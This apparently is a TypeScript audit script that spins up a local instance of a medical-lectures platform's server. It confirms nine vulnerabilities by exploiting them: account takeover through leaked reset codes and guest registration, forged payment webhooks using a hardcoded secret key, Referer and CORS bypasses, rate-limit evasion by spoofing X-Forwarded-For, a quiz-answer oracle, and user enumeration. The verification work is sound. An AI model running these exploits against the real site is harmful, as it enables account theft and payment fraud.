import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { fileURLToPath } from 'node:url';
import { app, readUsers, writeUsers, passwordResetCodes, processedPaymentEvents } from '../server/server.ts';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

async function runAuditVerifications() {
  console.log('=== STARTING SECURITY AUDIT VERIFICATION ===\n');

  const server = http.createServer(app);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));
  const address = server.address() as any;
  const baseUrl = `http://127.0.0.1:${address.port}`;
  console.log(`Ephemeral test server running at ${baseUrl}\n`);

  const results: Record<string, { status: 'CONFIRMED' | 'FAILED'; evidence: any }> = {};

  try {
    // ----------------------------------------------------
    // TEST 1: Password reset code leakage in /api/auth/forgot-password telegramUrl
    // ----------------------------------------------------
    console.log('Testing Issue 1: Password reset code leakage in /api/auth/forgot-password...');
    const forgotRes = await fetch(`${baseUrl}/api/auth/forgot-password`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ email: 'a.smirnov@student.med.ru' })
    });
    const forgotData = await forgotRes.json();
    const leakedCodeMatch = forgotData.telegramUrl?.match(/start=c_(\d{6})/);
    const leakedCode = leakedCodeMatch ? leakedCodeMatch[1] : null;

    if (leakedCode) {
      // Now verify we can immediately reset the password using this leaked code
      const resetRes = await fetch(`${baseUrl}/api/auth/reset-password`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          email: 'a.smirnov@student.med.ru',
          code: leakedCode,
          newPassword: 'HackedPassword123!'
        })
      });
      const resetData = await resetRes.json();

      results['VULN-01_PASSWORD_RESET_LEAK'] = {
        status: resetData.success ? 'CONFIRMED' : 'FAILED',
        evidence: {
          email: 'a.smirnov@student.med.ru',
          forgotResponse: forgotData,
          extractedCode: leakedCode,
          resetSuccess: resetData.success,
          newSessionToken: resetData.token
        }
      };
      console.log('  -> CONFIRMED: Reset code was leaked in telegramUrl and used to take over account!\n');
    } else {
      results['VULN-01_PASSWORD_RESET_LEAK'] = { status: 'FAILED', evidence: forgotData };
    }

    // ----------------------------------------------------
    // TEST 2: Unauthenticated Telegram Webhook Code Leakage
    // ----------------------------------------------------
    console.log('Testing Issue 2: Unauthenticated Telegram Webhook Code Leakage (/api/telegram/webhook)...');
    const tgRes = await fetch(`${baseUrl}/api/telegram/webhook`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        update_id: 10001,
        message: {
          message_id: 42,
          from: { id: 999999, first_name: 'Attacker' },
          chat: { id: 999999, type: 'private' },
          date: Math.floor(Date.now() / 1000),
          text: 'e.vasilieva@student.med.ru'
        }
      })
    });
    const tgData = await tgRes.json();
    const tgCodeMatch = tgData.text?.match(/<code>(\d{6})<\/code>/);
    const tgCode = tgCodeMatch ? tgCodeMatch[1] : null;

    if (tgCode) {
      results['VULN-02_TELEGRAM_WEBHOOK_CODE_LEAK'] = {
        status: 'CONFIRMED',
        evidence: {
          webhookResponse: tgData,
          extractedCode: tgCode
        }
      };
      console.log('  -> CONFIRMED: Telegram webhook returned 6-digit OTP directly in HTTP response body!\n');
    } else {
      results['VULN-02_TELEGRAM_WEBHOOK_CODE_LEAK'] = { status: 'FAILED', evidence: tgData };
    }

    // ----------------------------------------------------
    // TEST 3: Pre-Auth Account Takeover of Guest Paid Users
    // ----------------------------------------------------
    console.log('Testing Issue 3: Pre-Auth ATO of Paid Guest Accounts (/api/auth/register)...');
    // Ensure there is a guest paid account in users.json without passwordHash
    const guestEmail = `guest_buyer_${Date.now()}@example.com`;
    const users = readUsers();
    users.push({
      id: `usr_${Date.now()}_guest`,
      email: guestEmail,
      name: 'Legit Paying Customer',
      subscriptionTier: 'premium',
      subscriptionPlan: 'lifetime',
      unlockedLectures: ['lec-1', 'lec-2']
      // Notice: NO passwordHash!
    });
    writeUsers(users);

    // Attacker attempts to register this exact email with their own password
    const regRes = await fetch(`${baseUrl}/api/auth/register`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        email: guestEmail,
        password: 'AttackerSecretPassword999!',
        name: 'Attacker Impersonator'
      })
    });
    const regData = await regRes.json();

    if (regRes.status === 200 && regData.success && regData.token && regData.user?.subscriptionTier === 'premium') {
      results['VULN-03_GUEST_PAID_ACCOUNT_TAKEOVER'] = {
        status: 'CONFIRMED',
        evidence: {
          targetEmail: guestEmail,
          responseStatus: regRes.status,
          userCaptured: regData.user,
          assignedToken: regData.token
        }
      };
      console.log('  -> CONFIRMED: Attacker registered paid guest email and received full premium session!\n');
    } else {
      results['VULN-03_GUEST_PAID_ACCOUNT_TAKEOVER'] = { status: 'FAILED', evidence: { status: regRes.status, body: regData } };
    }

    // ----------------------------------------------------
    // TEST 4: Hardcoded PRODAMUS_SECRET_KEY Signature Forgery
    // ----------------------------------------------------
    console.log('Testing Issue 4: Hardcoded PRODAMUS_SECRET_KEY Webhook Signature Forgery...');
    const hardcodedSecret = 'd92ee3bb0dcdebc189dd610d205b547084b9c63a4ac3d4b9c278ef4616ea88e7';
    const targetVictimEmail = `free_student_${Date.now()}@student.med.ru`;

    // First register a free student
    await fetch(`${baseUrl}/api/auth/register`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        email: targetVictimEmail,
        password: 'password123',
        name: 'Free Student'
      })
    });

    const fakeOrderNum = `order_${Date.now()}_forged`;
    const webhookPayload = JSON.stringify({
      order_num: fakeOrderNum,
      payment_status: 'success',
      sum: '2990.00',
      customer_email: targetVictimEmail,
      customer_extra: JSON.stringify({ planId: 'lifetime' })
    });

    // Compute HMAC with hardcoded secret
    const forgedHmac = crypto.createHmac('sha256', hardcodedSecret).update(webhookPayload, 'utf8').digest('hex');

    const webhookRes = await fetch(`${baseUrl}/api/payments/webhook`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Sign': forgedHmac
      },
      body: webhookPayload
    });
    const webhookData = await webhookRes.json();

    // Check if user is now premium
    const updatedUsers = readUsers();
    const updatedStudent = updatedUsers.find(u => u.email === targetVictimEmail);

    if (webhookRes.status === 200 && webhookData.success && updatedStudent?.subscriptionTier === 'premium' && updatedStudent?.subscriptionPlan === 'lifetime') {
      results['VULN-04_HARDCODED_PRODAMUS_KEY_SIGNATURE_FORGERY'] = {
        status: 'CONFIRMED',
        evidence: {
          usedHardcodedSecret: hardcodedSecret,
          forgedSignature: forgedHmac,
          webhookResponse: webhookData,
          upgradedUser: {
            email: updatedStudent.email,
            tier: updatedStudent.subscriptionTier,
            plan: updatedStudent.subscriptionPlan,
            expiresAt: updatedStudent.subscriptionExpiresAt
          }
        }
      };
      console.log('  -> CONFIRMED: Forged Prodamus signature upgraded user to lifetime premium!\n');
    } else {
      results['VULN-04_HARDCODED_PRODAMUS_KEY_SIGNATURE_FORGERY'] = { status: 'FAILED', evidence: { status: webhookRes.status, body: webhookData } };
    }

    // ----------------------------------------------------
    // TEST 5: Educational Materials Direct Access via Referer Spoofing
    // ----------------------------------------------------
    console.log('Testing Issue 5: Educational Document Bypass via Referer Spoofing (/materials/ & /uploads/)...');
    // Request without Referer
    const noRefRes = await fetch(`${baseUrl}/materials/OD_palpation_mechnikov.pdf`);
    // Request with Spoofed Referer
    const spoofedRefRes = await fetch(`${baseUrl}/materials/OD_palpation_mechnikov.pdf`, {
      headers: { 'Referer': 'https://medlectures.ru/' }
    });

    if (noRefRes.status === 403 && spoofedRefRes.status === 200) {
      results['VULN-05_REFERER_SPOOFING_PDF_BYPASS'] = {
        status: 'CONFIRMED',
        evidence: {
          statusWithoutReferer: noRefRes.status,
          statusWithSpoofedReferer: spoofedRefRes.status,
          contentType: spoofedRefRes.headers.get('content-type'),
          contentLength: spoofedRefRes.headers.get('content-length')
        }
      };
      console.log('  -> CONFIRMED: Spoofing Referer header bypassed 403 content protection and returned 200 OK with full file!\n');
    } else {
      results['VULN-05_REFERER_SPOOFING_PDF_BYPASS'] = {
        status: 'FAILED',
        evidence: { noRefStatus: noRefRes.status, spoofedRefStatus: spoofedRefRes.status }
      };
    }

    // ----------------------------------------------------
    // TEST 6: CORS Insecure Substring Inclusion Matching
    // ----------------------------------------------------
    console.log('Testing Issue 6: CORS Insecure Substring Matching...');
    const attackerOrigin = 'https://attacker-medlectures.ru';
    const corsRes = await fetch(`${baseUrl}/api/health`, {
      headers: { 'Origin': attackerOrigin }
    });
    const allowOrigin = corsRes.headers.get('access-control-allow-origin');
    const allowCreds = corsRes.headers.get('access-control-allow-credentials');

    if (allowOrigin === attackerOrigin && allowCreds === 'true') {
      results['VULN-06_CORS_INSECURE_SUBSTRING_MATCHING'] = {
        status: 'CONFIRMED',
        evidence: {
          requestedOrigin: attackerOrigin,
          accessControlAllowOrigin: allowOrigin,
          accessControlAllowCredentials: allowCreds
        }
      };
      console.log('  -> CONFIRMED: Insecure origin "https://attacker-medlectures.ru" was granted credentials and CORS access!\n');
    } else {
      results['VULN-06_CORS_INSECURE_SUBSTRING_MATCHING'] = {
        status: 'FAILED',
        evidence: { allowOrigin, allowCreds }
      };
    }

    // ----------------------------------------------------
    // TEST 7: IP Spoofing in Rate Limiter
    // ----------------------------------------------------
    console.log('Testing Issue 7: Rate Limiter IP Spoofing via X-Forwarded-For...');
    // We make 15 requests to /api/admin/login with different X-Forwarded-For headers (limit is 5)
    let rateLimitTriggered = false;
    for (let i = 0; i < 12; i++) {
      const spoofedIp = `198.51.100.${i + 1}`;
      const r = await fetch(`${baseUrl}/api/admin/login`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'X-Forwarded-For': spoofedIp
        },
        body: JSON.stringify({ password: 'wrong_password' })
      });
      if (r.status === 429) {
        rateLimitTriggered = true;
        break;
      }
    }

    if (!rateLimitTriggered) {
      results['VULN-07_RATE_LIMITER_IP_SPOOFING'] = {
        status: 'CONFIRMED',
        evidence: {
          attemptsSent: 12,
          thresholdExpected: 5,
          rateLimitBypassed: true
        }
      };
      console.log('  -> CONFIRMED: Sent 12 failed admin logins with rotating X-Forwarded-For headers without hitting 429!\n');
    } else {
      results['VULN-07_RATE_LIMITER_IP_SPOOFING'] = { status: 'FAILED', evidence: 'Rate limit triggered' };
    }

    // ----------------------------------------------------
    // TEST 8: Quiz Answer Harvesting / Lack of Rate Limit
    // ----------------------------------------------------
    console.log('Testing Issue 8: Quiz Answer Evaluation Leakage & Unbounded Access (/api/quiz/evaluate)...');
    const quizEvalRes = await fetch(`${baseUrl}/api/quiz/evaluate`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        disciplineId: 'chem',
        quizId: 'quiz-chem-l1',
        answers: { 'chem-l1-q1': ['opt-1'] }
      })
    });
    const quizEvalData = await quizEvalRes.json();
    const hasPerQuestionGrading = Array.isArray(quizEvalData.questions) && quizEvalData.questions.length > 0 && typeof quizEvalData.questions[0].isCorrect === 'boolean';

    if (quizEvalRes.status === 200 && hasPerQuestionGrading) {
      results['VULN-08_QUIZ_EVALUATION_ORACLE'] = {
        status: 'CONFIRMED',
        evidence: {
          responseStatus: quizEvalRes.status,
          score: quizEvalData.score,
          firstQuestionLeak: quizEvalData.questions[0]
        }
      };
      console.log('  -> CONFIRMED: /api/quiz/evaluate acts as an evaluation oracle returning per-question isCorrect without rate limits!\n');
    } else {
      results['VULN-08_QUIZ_EVALUATION_ORACLE'] = { status: 'FAILED', evidence: quizEvalData };
    }

    // ----------------------------------------------------
    // TEST 9: User Enumeration on /api/auth/login
    // ----------------------------------------------------
    console.log('Testing Issue 9: User Enumeration on /api/auth/login...');
    const nonExistentRes = await fetch(`${baseUrl}/api/auth/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ email: 'nonexistent_user_99999@test.ru', password: 'wrong' })
    });
    const nonExistentData = await nonExistentRes.json();

    const existingRes = await fetch(`${baseUrl}/api/auth/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ email: 'a.smirnov@student.med.ru', password: 'wrong' })
    });
    const existingData = await existingRes.json();

    if (nonExistentData.error !== existingData.error) {
      results['VULN-09_USER_ENUMERATION'] = {
        status: 'CONFIRMED',
        evidence: {
          nonExistentError: nonExistentData.error,
          existingUserError: existingData.error
        }
      };
      console.log('  -> CONFIRMED: Distinct error messages allow full user enumeration!\n');
    } else {
      results['VULN-09_USER_ENUMERATION'] = { status: 'FAILED', evidence: { nonExistentData, existingData } };
    }

  } finally {
    server.close();
  }

  console.log('=== VERIFICATION SUMMARY ===');
  console.log(JSON.stringify(results, null, 2));
}

runAuditVerifications().catch(console.error);
